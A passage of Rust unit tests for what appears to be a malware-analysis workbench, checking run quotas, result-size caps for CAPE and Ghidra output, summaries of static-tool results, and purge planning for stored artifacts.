        assert_eq!((marker_run.run_id.as_str(), marker_run.owner.as_str()), ("run_x", "alice"));
    }

    #[test]
    fn archived_runs_count_toward_the_accounts_share_of_the_store() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("retained");
        let hash = "f".repeat(64);
        std::fs::write(dir.join(&hash), b"#!/bin/sh\necho hi\n").unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("PAYLOAD_DIRS", &dir) };
        let limit = workbench_domain::MAX_RETAINED_PER_OWNER;
        let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let answer = runtime.block_on(async {
            use crate::caller_limits_router_tests::{state, store};
            let state = state(&store(limit as u64, limit).await);
            let request = CreateRunRequest {
                payload_sha256: hash.clone(),
                target_url: String::new(),
                url_mode: String::new(),
                tools: Vec::new(),
                owner: "archiver".into(),
                recipe_id: String::new(),
                recipe_revision: 0,
                recipe_name: String::new(),
                analyzers: vec![WorkbenchSelection { analyzer_id: "deterministic".into(), ..Default::default() }],
                privacy: Default::default(),
                repeats: None,
            };
            create_run(&state, request).await
        });
        unsafe { std::env::remove_var("PAYLOAD_DIRS") };
        std::fs::remove_dir_all(&dir).ok();

        match answer {
            Err(CreateRunError::Validation(message)) => {
                assert!(message.contains("archived ones included"), "{message}")
            }
            Err(CreateRunError::Storage(error)) => panic!("storage: {error}"),
            Err(_) => panic!("refused for another reason"),
            Ok((run, _)) => panic!("queued {}", run.id),
        }
    }

    #[test]
    fn deterministic_analyzer_fails_cleanly_for_a_missing_payload() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!(
            "wb-deterministic-missing-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe {
            std::env::set_var("PAYLOAD_DIRS", dir.to_str().unwrap());
        }

        let hash = "b".repeat(64);
        let classification = classify_payload(b"");
        let mut child = new_deterministic_child();
        let result = submit_child(&hash, &classification, &mut child, &[], &Default::default());

        unsafe {
            std::env::remove_var("PAYLOAD_DIRS");
        }
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(result, Err("deterministic analysis failed".to_string()));
    }
}

#[cfg(test)]
mod named_result_tests {
    use super::*;

    /// #4667: "capa timed out" used to read as "0 capa capabilit(ies)".
    #[test]
    fn a_static_run_without_a_capa_answer_does_not_say_zero() {
        let partial = serde_json::json!({"capa_capabilities": null, "floss_strings": 271, "format": "PE", "static_coverage": "partial"});
        assert_eq!(statictools_summary(&partial), "no capa result; 271 FLOSS string(s); format PE; partial: a tool failed or could not be refreshed");
        let complete = serde_json::json!({"capa_capabilities": 0, "floss_strings": 3, "format": "ELF", "static_coverage": "complete"});
        assert_eq!(statictools_summary(&complete), "0 capa capabilit(ies); 3 FLOSS string(s); format ELF");
    }

    #[test]
    fn names_the_result_by_its_hash() {
        let body = br#"{"exit_status":"ok","completed_at":"2026-11-29T01:00:00+00:00"}"#;
        let sha = "a".repeat(64);
        let value = named_result_from_body(body, &sha).expect("valid json");
        assert_eq!(value["sha256"], sha.as_str());
        assert_eq!(value["exit_status"], "ok");
    }

    #[test]
    fn a_result_above_the_old_list_cap_still_parses() {
        // Ghidra results routinely exceed 1 MiB (the live one that stalled was 1.4 MB).
        let pad = "x".repeat(2 << 20);
        let body = format!(r#"{{"exit_status":"ok","pad":"{pad}"}}"#);
        assert!(body.len() > 1024 * 1024);
        let value = named_result_from_body(body.as_bytes(), &"c".repeat(64)).expect("parses");
        assert_eq!(value["exit_status"], "ok");
    }

    #[test]
    fn an_oversized_result_is_never_read() {
        // #4196: the live CAPE result was 87 MB. Its size alone decides; the
        // body is not read (the closure would panic) and nothing is parsed.
        let size = 87_208_255;
        let result = named_result_from(size, Some(1_796_094_467_000), &"c".repeat(64), || {
            panic!("an oversized result must not be read")
        });
        let NamedResult::TooLarge { size: seen, modified } = result else {
            panic!("expected TooLarge, got {result:?}");
        };
        assert_eq!(seen, size);
        assert!(modified.starts_with("2026-12-01T03:07:47"), "{modified}");
    }

    #[test]
    fn a_result_that_grew_past_the_cap_after_the_stat_is_too_large() {
        let result = named_result_from(10, None, &"c".repeat(64), || Ok((b"{".to_vec(), MAX_RESULT_READ_BYTES + 1)));
        assert!(matches!(result, NamedResult::TooLarge { .. }), "{result:?}");
    }

    #[test]
    fn a_call_trace_is_skipped_not_built() {
        // A CAPE-shaped result whose bulk is a behavior call trace: only the
        // envelope comes back, with the signature count.
        let call = r#"{"timestamp":"2026-12-01 03:01:02,123","api":"NtClose","status":true,"return":"0x00000000","arguments":[{"name":"Handle","value":"0x0000012c"}]}"#;
        let calls = vec![call; 20_000].join(",");
        let body = format!(
            r#"{{"exit_status":"ok","completed_at":"2026-12-01T03:07:47+00:00","score":10.0,"category":"file","signatures":[{{"name":"a"}},{{"name":"b"}}],"report":{{"behavior":{{"processes":[{{"calls":[{calls}]}}]}}}}}}"#
        );
        assert!(body.len() > 2 << 20);
        let NamedResult::Found(value) = named_result_from(body.len() as u64, None, &"d".repeat(64), || Ok((body.clone().into_bytes(), body.len() as u64))) else {
            panic!("a result within the cap is found");
        };
        let keys: Vec<&str> = value.as_object().unwrap().keys().map(String::as_str).collect();
        assert!(!keys.contains(&"report"), "{keys:?}");
        assert_eq!(value["signatures"], 2);
        let (state, _, summary) = cape_outcome(&value);
        assert_eq!(state, "completed");
        assert_eq!(summary, "malscore 10.0; 2 signature(s); file");
    }

    #[test]
    fn an_oversized_result_fails_its_child_instead_of_looping() {
        let mut child = WorkbenchChild {
            analyzer_id: "cape".into(),
            state: "running".into(),
            created_at: "2026-12-01T03:07:00+00:00".into(),
            attempts: 1,
            ..Default::default()
        };
        let result = NamedResult::TooLarge { size: 87_208_255, modified: "2026-12-01T03:07:47+00:00".into() };
        assert!(fail_on_oversized(&mut child, &result, "2026-12-01T03:08:00+00:00"));
        assert_eq!(child.state, "failed");
        assert!(child.reason.contains("84 MiB") && child.reason.contains("32 MiB"), "{}", child.reason);
        assert!(!child.cancelable);

        // An oversized result older than the child belongs to an earlier run.
        let mut newer = WorkbenchChild { state: "running".into(), created_at: "2026-12-01T04:00:00+00:00".into(), ..Default::default() };
        assert!(!fail_on_oversized(&mut newer, &result, "2026-12-01T04:01:00+00:00"));
        assert_eq!(newer.state, "running");
    }

    #[test]
    fn a_body_that_is_not_json_is_none() {
        assert!(named_result_from_body(b"not json", &"b".repeat(64)).is_none());
    }

    #[test]
    fn cape_outcome_reads_the_workers_result_envelope() {
        let (state, reason, summary) = cape_outcome(&json!({
            "exit_status": "ok", "score": 6.5, "category": "file",
            "signatures": [{"name": "a"}, {"name": "b"}],
        }));
        assert_eq!((state.as_str(), reason.as_str()), ("completed", ""));
        assert_eq!(summary, "malscore 6.5; 2 signature(s); file");

        let (state, _, summary) = cape_outcome(&json!({"exit_status": "ok", "score": null, "signatures": []}));
        assert_eq!(state, "completed");
        assert_eq!(summary, "malscore unscored; 0 signature(s); file");

        let (state, reason, summary) =
            cape_outcome(&json!({"exit_status": "error", "error": "isolation gate failed"}));
        assert_eq!((state.as_str(), reason.as_str(), summary.as_str()), ("failed", "isolation gate failed", ""));
        let (_, reason, _) = cape_outcome(&json!({"exit_status": "error"}));
        assert_eq!(reason, "CAPE analysis failed");
    }

    #[test]
    fn cape_requests_cancel_through_the_cape_spool() {
        assert!(matches!(marker_root("cape"), Some(Root::CapeRequests)));
    }


    #[test]
    fn a_purge_plan_covers_every_analyzer_and_spares_shared_or_older_results() {
        use crate::run_purge::Artifact;
        let sha = "d".repeat(64);
        let child = |id: &str, job: &str| WorkbenchChild { analyzer_id: id.into(), job: job.into(), created_at: "2026-12-01T10:00:00+00:00".into(), ..Default::default() };
        let run = WorkbenchRun {
            id: format!("run_{}", "e".repeat(64)),
            payload_sha256: sha.clone(),
            children: vec![
                child("linux-sandbox", "linux-20261201T100500Z-dddddddddddd"),
                child("browser-check", "windows-20261201T100600-dddddddddddd"),
                child("cape", ""),
                child("ghidra", ""),
                child("revdeck", ""),
                child("statictools", ""),
                child("deterministic", ""),
            ],
            tools: vec![
                crate::run_tools::ToolRef { sha256: "1".repeat(64), name: "a.exe".into(), ..Default::default() },
                crate::run_tools::ToolRef { sha256: "2".repeat(64), name: "b.exe".into(), ..Default::default() },
            ],
            ..Default::default()
        };
        let mut others = Referenced::default();
        others.results.insert(("revdeck".into(), sha.clone()));
        others.tools.insert("2".repeat(64));
        let done = |_: Root, suffix: &str, _: &str| match suffix {
            "_ghidra.json" => Some("2026-12-01T09:00:00+00:00".to_string()), // older than the run
            _ => Some("2026-12-01T10:30:00+00:00".to_string()),
        };
        let (artifacts, kept) = plan_artifacts(&run, &others, done);
        assert_eq!(
            artifacts,
            vec![
                Artifact::LinuxJob { job: "linux-20261201T100500Z-dddddddddddd".into() },
                Artifact::WindowsJob { job: "windows-20261201T100600-dddddddddddd".into() },
                Artifact::CapeResult { sha256: sha.clone() },
                Artifact::StatictoolsResult { sha256: sha.clone() },
                Artifact::Tool { sha256: "1".repeat(64) },
            ]
        );
        assert_eq!(kept.len(), 3, "{kept:?}");
        assert!(kept.iter().any(|k| k.contains("predates")));
        assert!(kept.iter().any(|k| k.contains("revdeck")));
        assert!(kept.iter().any(|k| k.contains("b.exe")));
    }
}
